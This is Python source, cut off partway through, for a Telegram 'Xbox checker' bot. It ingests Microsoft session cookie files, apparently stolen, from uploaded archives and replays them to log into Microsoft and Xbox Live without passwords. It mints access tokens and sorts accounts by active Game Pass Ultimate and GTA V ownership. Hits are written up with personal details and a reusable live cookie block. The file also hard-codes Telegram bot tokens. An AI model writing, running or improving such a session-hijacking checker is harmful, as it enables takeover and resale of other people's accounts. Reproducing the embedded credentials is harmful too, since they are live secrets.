# =========================================================================
# XBOX CHECKER BOT — @Xboxkaizencheckerbot
# Engine: strict active Ultimate + GTA5 ownership via collections v2.
# Queue: 5 global workers, honest status, guarded sends, disk persistence.
# =========================================================================
import os, sys, io, re, json, time, zipfile, tarfile, shutil, threading, traceback, tempfile, queue, random, string
import concurrent.futures
from datetime import datetime, date, timezone
from urllib.parse import unquote, urlparse, urljoin, urlencode, parse_qs, parse_qsl
from collections import defaultdict

# ---- Telegram ----
import telebot
from telebot import types

# ---- RAR / 7z optional ----
try:
    import rarfile
except Exception:
    rarfile = None
try:
    import py7zr
except Exception:
    py7zr = None

# =========================================================================
# CONFIG
# =========================================================================
BOT_TOKEN = "9166293038:AAGI2NwTXVwTX-7Ndu7dQCOtHTzkLxabd4M"
HITS_BOT_TOKEN = "8872438487:AAFg07ppOLktJGaKYXiY-niJgV-KPV7T5zE"
ADMIN_ID = 8627710307
HITS_CHAT_ID = None

MAX_STACK = 40
CONTAINERS = 5
THREADS_PER_SCAN = 5

FLOOD_WINDOW = 8.0
FLOOD_MAX_MSGS = 6

TMP_ROOT = "/tmp/xboxchecker"
os.makedirs(TMP_ROOT, exist_ok=True)
STATE_FILE = os.path.join(TMP_ROOT, "state.json")
STATE_LOCK = threading.Lock()

# =========================================================================
# ===== COOKIEX ENGINE — strict Ultimate + GTA5 ownership ==================
# =========================================================================
import requests, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from requests.adapters import HTTPAdapter

MSA_CLIENT = "00000000402B5328"
DESKTOP_REDIRECT = "https://login.live.com/oauth20_desktop.srf"
AUTHORIZE_URL = "https://login.live.com/oauth20_authorize.srf"
RPS_URL = "https://user.auth.xboxlive.com/user/authenticate"
XSTS_URL = "https://xsts.auth.xboxlive.com/xsts/authorize"
PROFILE_URL = "https://profile.xboxlive.com/users/me/profile/settings"
TITLEHUB_URL = "https://titlehub.xboxlive.com/users/xuid({xuid})/titles/titlehistory/decoration/Achievement,Image,Detail"
COLLECTIONS_URL = "https://collections.mp.microsoft.com/v6.0/collections/query"
COMMERCE_RP = "https://licensing.xboxlive.com"
PROFILE_LANDING_URL = "https://account.microsoft.com/?ref=MeControl&refd=account.microsoft.com"
SERVICES_PAGE_URL = "https://account.microsoft.com/services?lang=de-DE"
BILLING_ORDERS_URL = "https://account.microsoft.com/billing/orders"
SERVICES_API_CANDIDATES = (
    "https://account.microsoft.com/services/api/subscriptions",
    "https://account.microsoft.com/services/api/v1/subscriptions",
    "https://account.microsoft.com/services/api/v2/subscriptions",
    "https://account.microsoft.com/services/api/services",
    "https://account.microsoft.com/services/api/v1/services",
)
T_AUTH, T_API, T_WEB = 5, 6, 8
USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

GTA_NAMES = ("grand theft auto v", "grand theft auto 5", "gta v", "gta 5", "gta5")
GTA5_PRODUCT_IDS = [
    "9NBLGGH5R558",
    "9NBLGGH5R559",
    "9NBLGGH5R560",
    "9NBLGGH5R561",
    "BT6VG7KQN3K6",
]
GTA5_PRODUCT_IDS_SET = {p.upper() for p in GTA5_PRODUCT_IDS}

GP_PRIORITY = (
    ("Game Pass Ultimate", ("game pass ultimate", "ultimate", "cfq7ttc0khs0")),
    ("PC Game Pass", ("pc game pass", "game pass for pc", "cfq7ttc0kgq8")),
    ("Game Pass Premium", ("game pass premium", "cfq7ttc0p85b")),
    ("Game Pass Essential", ("game pass essential", "essential", "cfq7ttc0k5dj")),
    ("Game Pass Console", ("game pass console",)),
    ("Game Pass Core", ("game pass core", "xbox live gold")),
)
DEAD_WORDS = ("expired","expirou","expirada","expirado","cancelled","canceled","cancelada","cancelado",
              "revoked","revogada","refunded","inactive","inativo","ended","finalizada","past due","past_due",
              "suspended","disabled","payment failed","payment_failed","unpaid","in grace","grace period",
              "abgelaufen","gekündigt","gekuendigt","storniert","inaktiv","beendet","deaktiviert",
              "fehlgeschlagen","zahlung fehlgeschlagen","überfällig","ueberfaellig","gesperrt",
              "expiration","expire","outstanding","rejected","declined","chargeback","billing issue")
ACTIVE_WORDS = ("active","aktiv","aktiviert","abonniert","läuft","laeuft","enabled","recurring","subscribed")
HARD_KILL_FLAGS = (
    "paymentFailed","isPaymentFailed","pastDue","isPastDue",
    "inGracePeriod","isInGracePeriod","suspended","isSuspended",
    "isExpired","expired","isCancelled","cancelled","isDisabled",
    "isTerminated","terminated","renewalFailed","isRenewalFailed",
    "billingSuspended","accountSuspended","disableAutoRenew","autoRenewFailed"
)
MONTH_MAP = {
    "jan":1,"jan.":1,"january":1,"januar":1,"ene":1,"enero":1,
    "feb":2,"feb.":2,"february":2,"februar":2,"febrero":2,
    "mar":3,"mar.":3,"march":3,"märz":3,"mär.":3,"mrz":3,"maerz":3,"marzo":3,
    "apr":4,"apr.":4,"april":4,"abril":4,
    "may":5,"mai":5,"mayo":5,
    "jun":6,"jun.":6,"june":6,"juni":6,"junio":6,
    "jul":7,"jul.":7,"july":7,"juli":7,"julio":7,
    "aug":8,"aug.":8,"august":8,"agosto":8,
    "sep":9,"sep.":9,"sept":9,"sept.":9,"september":9,"septiembre":9,
    "oct":10,"oct.":10,"october":10,"okt":10,"okt.":10,"oktober":10,"octubre":10,
    "nov":11,"nov.":11,"november":11,"noviembre":11,
    "dec":12,"dec.":12,"december":12,"dez":12,"dez.":12,"dezember":12,"diciembre":12,
}
TODAY = date.today()
_debug_lock = threading.Lock(); _debug_dumped = False
DEBUG_DUMP = "/tmp/xboxchecker/debug_first_expired.txt"

def dump_debug(stage, label, detail):
    global _debug_dumped
    with _debug_lock:
        if _debug_dumped: return
        _debug_dumped = True
        try:
            with open(DEBUG_DUMP, "w", encoding="utf-8") as f:
                f.write(f"stage: {stage}\nlabel: {label}\ntime: {datetime.now()}\n{detail[:12000]}\n")
        except Exception: pass

def parse_date_any(raw):
    if raw is None: return None
    if isinstance(raw,(int,float)):
        try:
            ts=float(raw); ts/=1000.0 if ts>1e12 else 1.0
            if ts>1e9: return datetime.fromtimestamp(ts,tz=timezone.utc).date()
        except: return None
        return None
    s=str(raw).strip()
    if not s: return None
    m=re.match(r"^(\d{4})[-/](\d{1,2})[-/](\d{1,2})",s)
    if m:
        try: return date(int(m.group(1)),int(m.group(2)),int(m.group(3)))
        except: return None
    m=re.match(r"^(\d{1,2})[./](\d{1,2})[./](\d{4})",s)
    if m:
        a,b,y=int(m.group(1)),int(m.group(2)),int(m.group(3))
        d,mo=(a,b) if a>12 else ((b,a) if b>12 else (a,b))
        try: return date(y,mo,d)
        except: return None
    m=re.match(r"^(\d{1,2})(?:st|nd|rd|th)?\.?\s+([A-Za-zäöüÄÖÜß.]+)[,\s]+(\d{4})",s)
    if m:
        key=m.group(2).lower().rstrip(".")
        mo=MONTH_MAP.get(key) or MONTH_MAP.get(key+".")
        if mo:
            try: return date(int(m.group(3)),mo,int(m.group(1)))
            except: return None
    m=re.match(r"^([A-Za-zäöüÄÖÜß.]+)\s+(\d{1,2})(?:st|nd|rd|th)?,?\s+(\d{4})",s)
    if m:
        key=m.group(1).lower().rstrip(".")
        mo=MONTH_MAP.get(key) or MONTH_MAP.get(key+".")
        if mo:
            try: return date(int(m.group(3)),mo,int(m.group(2)))
            except: return None
    return None

def parse_header_meta(text):
    meta={}
    m=re.search(r"Email\s*:\s*([^\s\r\n]+)",text,re.IGNORECASE)
    if m: meta["email"]=m.group(1).strip()
    return meta

def extract_email_from_entries(entries):
    jar={e["name"]:e["value"] for e in entries}
    for key in ("JSHP","JSH"):
        val=jar.get(key,"")
        if val:
            m=re.search(r"\$([^$]+@[^$]+)\$",val)
            if m: return unquote(m.group(1)).strip()
    mp=jar.get("MSPPre","")
    if mp:
        m=re.match(r"([^|]+@[^|]+)",mp)
        if m: return m.group(1).strip()
    return ""

def parse_cookie_text(text):
    decoded=unquote(text); meta=parse_header_meta(decoded); entries=[]
    for line in decoded.splitlines():
        s=line.strip()
        if not s or s.startswith("#"): continue
        parts=s.split("\t")
        if len(parts)>=7:
            domain=parts[0].strip().lower(); path=parts[2].strip() or "/"
            name=parts[5].strip(); value="\t".join(parts[6:]).strip()
            if name and value and (any(d in domain for d in ("live.com","microsoft","xbox","msn.com")) or not domain):
                entries.append({"domain":domain or "login.live.com","name":name,"value":value,"path":path})
    if not entries: return None
    names={e["name"] for e in entries}
    if not (names & {"MSPRequ","MSPPre","OParams","OParams1","WLSSC","SDIDC","JSHP","JSH","MSAAUTHP","MSPCID","__Host-MSAAUTHP","MSPOK","__Host-MSAAUTH"}):
        return None
    email=meta.get("email","") or extract_email_from_entries(entries)
    block="\n".join(l.strip() for l in decoded.splitlines() if l.strip() and "\t" in l and len(l.strip().split("\t"))>=7)
    return email, entries, block

def domain_matches(host, cookie_domain):
    host=(host or "").lower().split(":")[0]; cd=(cookie_domain or "").lower().lstrip(".")
    if not cd: return True
    return host==cd or host.endswith("."+cd)

def build_cookie_header_for_host(entries, url, force_account_cookies=False):
    host=urlparse(url).hostname or ""
    if force_account_cookies:
        matched=[e for e in entries if any(d in e["domain"] for d in ("account.microsoft.com","microsoft.com"))]
    else:
        matched=[e for e in entries if domain_matches(host,e["domain"])]
    best={}
    for e in sorted(matched,key=lambda x:len(x["domain"]),reverse=True):
        if e["name"] not in best: best[e["name"]]=e["value"]
    ordered=["AMCAccessToken","AMCSecAuthJWT","AMCSecAuth","AMC-MS-CV",
             "MSPRequ","MSPPre","MSPCID","MSPOK","__Host-MSAAUTHP","__Host-MSAAUTH","MSAAUTHP",
             "JSHP","JSH","WLSSC","OParams","OParams1","OParams2","SDIDC",
             "MUID","ANON","NAP","uaid","MSCC","msal.cache.encryption","fptctx2","market","PPLState",
             "esctx","buid","stsservicecookie","brcap","fpc","x-ms-gateway-slice"]
    parts,used=[],set()
    for k in ordered:
        if k in best and best[k]: parts.append(f"{k}={best[k]}"); used.add(k)
    for k,v in best.items():
        if k not in used and v: parts.append(f"{k}={v}")
    return "; ".join(parts)

def rebuild_cookie_block(entries):
    seen, out = set(), []
    for e in entries:
        dom = (e.get("domain") or "login.live.com").lstrip(".")
        name = e.get("name") or ""
        val = e.get("value") or ""
        if not name or not val: continue
        key = (dom, name)
        if key in seen: continue
        seen.add(key)
        out.append(f"{dom}\tTRUE\t{e.get('path','/')}\tFALSE\t0\t{name}\t{val}")
    return "\n".join(out)

def strip_prompt_login(url):
    if "login.microsoftonline.com" not in url.lower(): return url
    p=urlparse(url); qs=parse_qsl(p.query,keep_blank_values=True); nq=[]; saw=False
    for k,v in qs:
        if k.lower()=="prompt": saw=True; continue
        nq.append((k,v))
    if not saw: nq.append(("prompt","none"))
    return p._replace(query=urlencode(nq)).geturl()

def sso_follow_capture_all(session, entries):
    hops=[]; url=PROFILE_LANDING_URL
    for hop in range(10):
        headers={"User-Agent":USER_AGENT,"Cookie":build_cookie_header_for_host(entries,url),
                 "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                 "Accept-Language":"de-DE,de;q=0.9,en-US;q=0.8","Referer":"https://www.microsoft.com/de-de",
                 "Upgrade-Insecure-Requests":"1"}
        try: r=session.get(url,headers=headers,allow_redirects=False,timeout=T_WEB)
        except Exception as e: hops.append((url,0,f"exc:{type(e).__name__}","",{})); break
        for ck in session.cookies:
            entries.append({"domain":ck.domain or urlparse(url).hostname or "","name":ck.name,"value":ck.value,"path":ck.path or "/"})
        loc=r.headers.get("Location") or r.headers.get("location") or ""
        hops.append((url,r.status_code,loc,r.text or "",{ck.name:ck.value for ck in session.cookies}))
        if r.status_code in (301,302,303,307,308) and loc:
            nxt=urljoin(url,loc)
            if "login.microsoftonline.com" in nxt.lower():
                nxt=strip_prompt_login(nxt)
            url=nxt; continue
        if "account.microsoft.com/services" in url.lower():
            return url, r.status_code, r.text or "", hops
        if "account.microsoft.com" in url.lower() and r.status_code==200:
            url=SERVICES_PAGE_URL; continue
        break
    return url, hops[-1][1] if hops else 0, hops[-1][3] if hops else "", hops

def extract_json_blocks(html_text):
    blocks=[]
    for pat in (r'<script[^>]*type=["\']application/json["\'][^>]*>(.*?)</script>',
                r'<script[^>]*id=["\']__NEXT_DATA__["\'][^>]*>(.*?)</script>',
                r'window\.__PRELOADED_STATE__\s*=\s*(\{.*?\});',
                r'window\.__INITIAL_STATE__\s*=\s*(\{.*?\});'):
        for m in re.finditer(pat,html_text,re.DOTALL|re.IGNORECASE):
            txt=m.group(1).strip()
            if not txt: continue
            txt=re.sub(r'\\u([0-9a-fA-F]{4})',lambda x:chr(int(x.group(1),16)),txt)
            try: blocks.append(json.loads(txt))
            except: pass
    return blocks

def detect_tier_in_text(text):
    t=(text or "").lower()
    for tier,needles in GP_PRIORITY:
        if any(n in t for n in needles): return tier
    return ""

def entry_is_active(item):
    if not isinstance(item,dict): return False,"",""
    try: blob=json.dumps(item).lower()
    except: blob=str(item).lower()
    for k in HARD_KILL_FLAGS:
        v=item.get(k)
        if v is True or (isinstance(v,str) and v.lower() in ("true","1","yes")):
            return False,"",f"kill_flag:{k}"
    if any(w in blob for w in DEAD_WORDS): return False,"","dead_word"
    status=str(item.get("status") or item.get("Status") or item.get("state") or item.get("State") or item.get("recurrenceState") or "").strip().lower()
    if any(w in status for w in DEAD_WORDS): return False,"",status
    af=None
    for k in ("active","isActive","IsActive","is_active"):
        if k in item and item[k] is not None:
            v=item[k]
            af=v if isinstance(v,bool) else (v.strip().lower()=="true" if isinstance(v,str) else None)
            break
    if af is False: return False,"",status
    for k in ("nextChargeDate","NextChargeDate","nextBillingDate","NextBillingDate","renewalDate","RenewalDate","nextPaymentDate","nextPayment"):
        if item.get(k):
            nd=parse_date_any(item[k])
            if nd is not None and nd<TODAY:
                return False,nd.isoformat(),f"overdue:{k}"
    er=None
    for k in ("expirationDate","ExpirationDate","expires","Expires","endDate","EndDate","currentPeriodEnd","validUntil","ValidUntil","endTime"):
        if item.get(k): er=item[k]; break
    if er is not None:
        d=parse_date_any(er)
        if d is not None:
            if d<TODAY: return False,d.isoformat(),status or "expired_past"
            return True,d.isoformat(),status or "active"
        return False,str(er),status or "bad_expiry"
    if af is True or any(w in status for w in ACTIVE_WORDS):
        return True,"",status or "active"
    return False,"",status or "unknown"

def walk_json_subs(obj,out,seen,depth=0):
    if depth>12 or obj is None: return
    if isinstance(obj,dict):
        nk=("DisplayName","ProductTitle","Name","SubscriptionName","title","serviceName","productTitle","ProductName","friendlyName","subtitle")
        name=next((str(obj[k]).strip() for k in nk if k in obj and isinstance(obj[k],str) and obj[k].strip()),"")
        if name and any(kw in name.lower() for kw in ("game pass","ultimate","essential","premium","pc game pass","core","console","xbox game pass")):
            ok,exp_str,st=entry_is_active(obj)
            if ok:
                key=f"{name}|{exp_str}"
                if key not in seen:
                    seen.add(key); out.append({"title":name,"expiry":exp_str or "UNVERIFIED","status":st or "active"})
        for v in obj.values():
            if isinstance(v,(dict,list)): walk_json_subs(v,out,seen,depth+1)
    elif isinstance(obj,list):
        for it in obj:
            if isinstance(it,(dict,list)): walk_json_subs(it,out,seen,depth+1)

def scan_html_for_active_sub(html_text):
    import html as html_mod
    if not html_text: return [], ""
    text=re.sub(r'\\u([0-9a-fA-F]{4})',lambda x:chr(int(x.group(1),16)),html_mod.unescape(html_text))
    plain=re.sub(r'\s+',' ',re.sub(r'<[^>]+>',' ',text))
    low=plain.lower()
    tier=detect_tier_in_text(plain)
    active=[]
    if not tier: return active, ""
    idx=low.find(tier.lower().split()[0]) if tier else -1
    if idx<0:
        for kw in ("game pass","ultimate"):
            idx=low.find(kw)
            if idx>=0: break
    ctx=low[max(0,idx-300):idx+300] if idx>=0 else low
    if any(w in ctx for w in DEAD_WORDS): return active, tier
    if "storniere abonnements" in ctx or "cancelled subscriptions" in ctx or "stornierte abonnements" in ctx:
        return active, tier
    if "payment failed" in ctx or "zahlung fehlgeschlagen" in ctx:
        return active, tier
    dates=[]
    for m in re.finditer(r'(\d{1,2}[./]\d{1,2}[./]\d{4}|\d{4}[-/]\d{1,2}[-/]\d{1,2}|\d{1,2}\.?\s+[A-Za-zäöüÄÖÜß.]+\s+\d{4}|[A-Za-zäöüÄÖÜß.]+\s+\d{1,2},?\s+\d{4})', plain):
        d=parse_date_any(m.group(1))
        if d: dates.append(d)
    future=[d for d in dates if d>=TODAY]
    has_active_word=any(w in ctx for w in ACTIVE_WORDS)
    if future:
        active.append({"title":tier,"expiry":max(future).isoformat(),"status":"active"})
    elif has_active_word:
        active.append({"title":tier,"expiry":"UNVERIFIED","status":"active"})
    return active, tier

def billing_latest_payment_failed(session, entries):
    import html as html_mod
    amc_tok = next((e["value"] for e in entries if e["name"]=="AMCAccessToken"), "")
    h={"User-Agent":USER_AGENT,
       "Cookie":build_cookie_header_for_host(entries,BILLING_ORDERS_URL,force_account_cookies=True),
       "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
       "Accept-Language":"de-DE,de;q=0.9,en-US;q=0.8",
       "Referer":SERVICES_PAGE_URL,"Upgrade-Insecure-Requests":"1"}
    if amc_tok: h["Authorization"]=f"Bearer {amc_tok}"
    try:
        r=session.get(BILLING_ORDERS_URL,headers=h,timeout=T_WEB)
        txt=r.text or ""
        if r.status_code!=200 or not txt:
            return False, f"billing_status:{r.status_code}"
        plain=re.sub(r'\s+',' ',re.sub(r'<[^>]+>',' ',html_mod.unescape(txt)))
        low=plain.lower()
        idx=low.find("xbox game pass ultimate")
        if idx<0: idx=low.find("game pass ultimate")
        if idx<0: return False, "no_gp_order"
        ctx=low[max(0,idx-400):idx+600]
        failed=any(w in ctx for w in ("payment failed","zahlung fehlgeschlagen","past due","überfällig","ueberfaellig","failed"))
        if failed: return True, "latest_gp_order_payment_failed"
        return False, "latest_gp_order_ok"
    except Exception as e:
        return False, f"billing_exc:{type(e).__name__}"

def mint_token(session, entries, scope):
    ck=build_cookie_header_for_host(entries,AUTHORIZE_URL)
    headers={"User-Agent":USER_AGENT,"Cookie":ck,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Accept-Language":"en-US,en;q=0.9"}
    params={"client_id":MSA_CLIENT,"redirect_uri":DESKTOP_REDIRECT,"scope":scope,"response_type":"token","prompt":"none","locale":"en"}
    uaid=next((e["value"] for e in entries if e["name"]=="uaid"),"")
    if uaid: params["uaid"]=uaid
    try: r=session.get(AUTHORIZE_URL,params=params,headers=headers,allow_redirects=False,timeout=T_AUTH)
    except: return ""
    if r.status_code in (400,401,403,429,503): return ""
    loc=r.headers.get("Location","") or r.headers.get("location","")
    for _ in range(2):
        if not loc: break
        if "access_token=" in loc:
            frag=loc.split("#",1)[-1] if "#" in loc else loc.split("?",1)[-1]
            tok=parse_qs(frag).get("access_token",[""])[0]
            if tok: return unquote(tok)
        try: r=session.get(loc,headers=headers,allow_redirects=False,timeout=T_AUTH)
        except: break
        loc=r.headers.get("Location","") or r.headers.get("location","")
    return ""

def xsts_authorize(session, xbl_token, rp):
    try:
        xs=session.post(XSTS_URL,json={"Properties":{"SandboxId":"RETAIL","UserTokens":[xbl_token]},"RelyingParty":rp,"TokenType":"JWT"},
                        headers={"Content-Type":"application/json","Accept":"application/json"},timeout=T_API)
    except: return None
    if xs.status_code!=200: return None
    try: return xs.json()
    except: return None

def fetch_profile_titles(session, xsts_token, uhs, xuid):
    auth_h={"Authorization":f"XBL3.0 x={uhs};{xsts_token}","Accept":"application/json","x-xbl-contract-version":"2","Accept-Language":"en-US","User-Agent":USER_AGENT}
    profile={"gamertag":"N/A","gamerscore":"0","gs_int":0,"account_tier":"","real_name":"","country":""}
    titles=[]
    try:
        r=session.get(PROFILE_URL+"?settings=Gamertag,Gamerscore,AccountTier,ModernGamertag,RealName,Country",headers=auth_h,timeout=T_API)
        if r.status_code==200:
            for s in r.json().get("profileUsers",[{}])[0].get("settings",[]):
                sid,val=s.get("id"),s.get("value","")
                if sid=="Gamertag" and val: profile["gamertag"]=val
                elif sid=="Gamerscore": profile["gamerscore"]=str(val); profile["gs_int"]=int(val) if str(val).isdigit() else 0
                elif sid=="AccountTier": profile["account_tier"]=val
                elif sid=="ModernGamertag" and val and profile["gamertag"]=="N/A": profile["gamertag"]=val
                elif sid=="RealName": profile["real_name"]=val
                elif sid=="Country": profile["country"]=val
    except: pass
    if xuid:
        try:
            r=session.get(TITLEHUB_URL.format(xuid=xuid),headers=auth_h,timeout=T_API)
            if r.status_code==200:
                for t in r.json().get("titles",[]) or []:
                    ach=t.get("achievement") or {}
                    if not ach: ach=(t.get("detail") or {}).get("achievement") or {}
                    titles.append({"name":(t.get("name") or "Unknown").strip(),
                                   "titleId":t.get("titleId",""),
                                   "current_gs":int(ach.get("currentGamerscore",0) or 0),
                                   "total_gs":int(ach.get("totalGamerscore",0) or 0)})
        except: pass
    return profile,titles


def _commerce_token(session, ms_tok):
    if not ms_tok:
        return "", ""
    rps_ok = None
    for prefix in ("d=", "", "t="):
        try:
            xr = session.post(
                RPS_URL,
                json={"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com",
                                     "RpsTicket": f"{prefix}{ms_tok}"},
                      "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"},
                headers={"Content-Type": "application/json", "Accept": "application/json"},
                timeout=T_API)
        except Exception:
            continue
        if xr.status_code == 200:
            rps_ok = xr.json()
            break
    if not rps_ok:
        return "", ""
    uhs = rps_ok["DisplayClaims"]["xui"][0]["uhs"]
    comm = xsts_authorize(session, rps_ok["Token"], COMMERCE_RP)
    if not comm:
        return "", uhs
    return comm.get("Token", ""), uhs


def _blob_has_gta5(blob):
    low = (blob or "").lower()
    for pid in GTA5_PRODUCT_IDS_SET:
        if pid.lower() in low:
            return f"pid:{pid}"
    for g in GTA_NAMES:
        if g in low:
            return f"name:{g}"
    return ""


def check_gta5_ownership(session, ms_tok, xuid):
    if not xuid:
        return False, "no_xuid"
    if not ms_tok:
        return False, "no_msa_token"

    xsts_commerce, uhs = _commerce_token(session, ms_tok)
    if not xsts_commerce:
        return False, "no_commerce_token"

    xbl_auth = f"XBL3.0 x={uhs};{xsts_commerce}"

    try:
        body = {
            "beneficiaries": [{"identityType": "XUID", "identityValue": xuid}],
            "entitlementFilters": [],
            "productIds": GTA5_PRODUCT_IDS,
            "sandbox": "RETAIL",
            "validityTypes": ["All"],
        }
        r = session.post(
            COLLECTIONS_URL,
            json=body,
            headers={
                "Authorization": xbl_auth,
                "Content-Type": "application/json",
                "Accept": "application/json",
                "User-Agent": USER_AGENT,
                "x-xbl-contract-version": "2",
            },
            timeout=T_API)
        if r.status_code == 200:
            j = r.json()
            items = j.get("items") or j.get("collections") or []
            for it in items:
                pid = (it.get("productId") or "").upper()
                if pid in GTA5_PRODUCT_IDS_SET:
                    return True, f"collections_owned:{pid}"
            if items:
                hit = _blob_has_gta5(json.dumps(j))
                if hit and any((it.get("entitlementStatus") or "").lower() in ("", "owned", "active") for it in items):
                    return True, f"collections_match:{hit}"
        else:
            return False, f"collections_http:{r.status_code}"
    except Exception as e:
        return False, f"collections_exc:{type(e).__name__}"

    return False, "collections_no_gta5"


def check_cookie(label, entries, cookie_block, stop_event=None):
    session=requests.Session(); session.verify=False
    adapter=HTTPAdapter(pool_connections=20,pool_maxsize=20)
    session.mount("https://",adapter); session.mount("http://",adapter)
    session.headers.update({"User-Agent":USER_AGENT,"Accept-Language":"de-DE,de;q=0.9,en-US;q=0.8"})
    try:
        final_url, final_status, final_html, hops = sso_follow_capture_all(session, entries)
        logs=[]; active_from_hops=[]; seen=set()
        for i,(u,st,loc,body,ckdict) in enumerate(hops):
            logs.append(f"hop{i} {st} {u[:90]} len={len(body)}")
            if body:
                for blob in extract_json_blocks(body):
                    walk_json_subs(blob,active_from_hops,seen)
                sub, _ = scan_html_for_active_sub(body)
                for s in sub:
                    k=f"{s['title']}|{s['expiry']}"
                    if k not in seen: seen.add(k); active_from_hops.append(s)
        tier_html=detect_tier_in_text(" ".join(a["title"] for a in active_from_hops)) if active_from_hops else ""

        if stop_event is not None and stop_event.is_set():
            return {"status":"expired","info":"cancelled"}

        tokens={}
        for name,scope in (("user_auth","service::user.auth.xboxlive.com::MBI_SSL"),("xbl","service::user.auth.xboxlive.com::MBI_SSL")):
            t=mint_token(session,entries,scope)
            if t: tokens[name]=t
        profile,titles,extras=None,[],[]
        xsts_live,uhs,xuid="","",""
        ms_tok=tokens.get("xbl") or tokens.get("user_auth")
        if ms_tok:
            rps_ok=None
            for prefix in ("d=","","t="):
                try:
                    xr=session.post(RPS_URL,json={"Properties":{"AuthMethod":"RPS","SiteName":"user.auth.xboxlive.com","RpsTicket":f"{prefix}{ms_tok}"},"RelyingParty":"http://auth.xboxlive.com","TokenType":"JWT"},
                                    headers={"Content-Type":"application/json","Accept":"application/json"},timeout=T_API)
                except: continue
                if xr.status_code==200: rps_ok=xr.json(); break
            if rps_ok:
                xbl_token=rps_ok["Token"]; uhs=rps_ok["DisplayClaims"]["xui"][0]["uhs"]
                xsts_live_data=xsts_authorize(session,xbl_token,"http://xboxlive.com")
                if xsts_live_data:
                    xsts_live=xsts_live_data["Token"]
                    xui=xsts_live_data.get("DisplayClaims",{}).get("xui",[{}])[0]
                    xuid=xui.get("xid",""); gamertag=xui.get("gtg","")
                    profile,titles=fetch_profile_titles(session,xsts_live,uhs,xuid)
                    if gamertag and profile["gamertag"] in ("N/A","",None): profile["gamertag"]=gamertag
                    extras=[gamertag,xuid]

        if stop_event is not None and stop_event.is_set():
            return {"status":"expired","info":"cancelled"}

        xhr_active=[]; xhr_logs=[]
        amc_tok = next((e["value"] for e in entries if e["name"]=="AMCAccessToken"), "")
        raw_dump=""
        for url in SERVICES_API_CANDIDATES:
            if stop_event is not None and stop_event.is_set():
                return {"status":"expired","info":"cancelled"}
            h={"User-Agent":USER_AGENT,
               "Cookie":build_cookie_header_for_host(entries,url,force_account_cookies=True),
               "Accept":"application/json, text/plain, */*",
               "Accept-Language":"de-DE,de;q=0.9,en-US;q=0.8",
               "Referer":SERVICES_PAGE_URL,"Origin":"https://account.microsoft.com",
               "X-Requested-With":"XMLHttpRequest"}
            if amc_tok: h["Authorization"]=f"Bearer {amc_tok}"
            try:
                r=session.get(url,headers=h,timeout=T_API)
                txt=r.text or ""
                xhr_logs.append(f"api {url[-45:]} -> {r.status_code} len={len(txt)}")
                if r.status_code==200 and txt:
                    if not raw_dump and "subscriptions" in url: raw_dump=txt[:2500]
                    try:
                        data=r.json(); walk_json_subs(data,xhr_active,seen)
                    except Exception as e:
                        xhr_logs.append(f"  json_err:{e}")
                    sub, _ = scan_html_for_active_sub(txt)
                    for s in sub:
                        k=f"{s['title']}|{s['expiry']}"
                        if k not in seen: seen.add(k); xhr_active.append(s)
            except Exception as e:
                xhr_logs.append(f"api {url[-45:]} -> exc:{type(e).__name__}")

        billing_failed, billing_note = billing_latest_payment_failed(session, entries)
        xhr_logs.append(f"billing: failed={billing_failed} note={billing_note}")

        tier_xhr=detect_tier_in_text(" ".join(a["title"] for a in xhr_active)) if xhr_active else ""
        chosen=tier_html or tier_xhr
        if billing_failed: chosen=""

        live_block = rebuild_cookie_block(entries) or cookie_block

        if chosen and "ultimate" in chosen.lower():
            if profile is None:
                profile={"gamertag":"UNVERIFIED","gamerscore":"0","gs_int":0,"account_tier":"","real_name":"","country":""}; titles=[]
            gta5_owned, gta5_note = check_gta5_ownership(session, ms_tok, xuid)
            all_act=active_from_hops+xhr_active
            exp_dates=[a.get("expiry") for a in all_act if a.get("expiry") and a.get("expiry")!="UNVERIFIED"]
            data={"email":label if "@" in label else "","gamertag":profile["gamertag"],"gamerscore":profile["gamerscore"],"gs_int":profile["gs_int"],
                  "xuid":extras[1] if len(extras)>1 else "N/A","country":profile["country"] or "UNVERIFIED","account_tier":profile["account_tier"],
                  "real_name":profile["real_name"],"titles":titles,"total_titles":len(titles),"has_gamepass":True,"gp_type":chosen,
                  "verified_expiry":max(exp_dates) if exp_dates else "UNVERIFIED","verify_note":"live_paid_active",
                  "source":"services_api_subscriptions" if tier_xhr else "sso_hops",
                  "has_gta5":gta5_owned,"gta5_note":gta5_note,"cookie_block":live_block}
            return {"status":"gta5_with_sub" if gta5_owned else "gamepass","data":data}

        dump_debug("no_live_active",label,
                   f"final_url={final_url}\nfinal_status={final_status}\nfinal_len={len(final_html)}\n"
                   f"tokens={list(tokens.keys())}\nactive_hops={len(active_from_hops)}\nxhr={len(xhr_active)}\n"
                   f"billing_failed={billing_failed} billing_note={billing_note}\n"
                   + "\n".join(logs+xhr_logs) + "\n--- RAW SUBSCRIPTIONS HEAD ---\n" + raw_dump)
        return {"status":"expired","info":f"billing:{billing_note}|no_live_ultimate"}
    except Exception as e:
        return {"status":"error","info":f"exc:{type(e).__name__}:{str(e)[:60]}"}
    finally:
        try: session.close()
        except: pass

def build_report(data,bucket,label):
    lines=["==================================================",f"BUCKET         : {bucket.upper()}",f"EMAIL          : {data.get('email') or label}",
           f"GAMERTAG       : {data.get('gamertag','N/A')}",f"XUID           : {data.get('xuid','N/A')}",f"COUNTRY        : {data.get('country','UNVERIFIED')}",
           f"GAMERSCORE     : {data.get('gamerscore','0')}",f"ACTIVE SUB     : {data.get('gp_type')}",f"NEXT CHARGE    : {data.get('verified_expiry','N/A')}",
           f"VERIFY NOTE    : {data.get('verify_note','')}",f"SOURCE         : {data.get('source','')}",f"VERIFIED TODAY : {TODAY}",
           f"GTA 5          : {'OWNED' if data.get('has_gta5') else 'NOT OWNED'} ({data.get('gta5_note','')})",
           f"TOTAL TITLES   : {data.get('total_titles',0)}","=================================================="]
    titles=data.get("titles",[])
    played=sorted([t for t in titles if t.get("current_gs",0)>0],key=lambda t:t.get("current_gs",0),reverse=True)
